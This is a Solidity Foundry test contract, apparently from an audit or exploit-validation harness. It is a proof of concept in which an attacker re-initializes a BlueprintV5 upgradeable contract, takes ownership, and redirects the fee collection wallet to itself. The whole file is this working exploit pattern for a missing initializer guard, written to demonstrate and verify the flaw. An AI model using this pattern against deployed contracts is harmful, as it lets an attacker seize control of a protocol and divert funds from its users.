// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // Sanity: deployer (admin) currently owns the protocol after setUp's initialize()
        address admin = address(this);
        assertEq(blueprint.owner(), admin, "owner should be admin before attack");

        // Attacker attempts to (re-)initialize the V5 implementation to reset
        // state and take ownership. If no initializer guard effectively protects
        // the already-initialized contract, this succeeds and __Ownable_init
        // transfers ownership to the caller (attacker).
        address attacker = makeAddr("attacker");
        vm.startPrank(attacker);
        bool ok = _bypass(
            "reinitializeV5TakeOwnership",
            address(blueprint),
            abi.encodeCall(BlueprintV5.initialize, ())
        );
        vm.stopPrank();

        // Harmful outcome must hold: re-initialization succeeded and the
        // attacker now owns the protocol (can upgrade/steal funds).
        assertTrue(ok, "re-initialization was blocked");
        assertEq(blueprint.owner(), attacker, "attacker did not gain ownership");

        // Attacker with owner powers can now redirect the fee collection wallet
        vm.prank(attacker);
        blueprint.setFeeCollectionWalletAddress(attacker);
        assertEq(blueprint.feeCollectionWalletAddress(), attacker, "fee wallet not hijacked");
    }
}
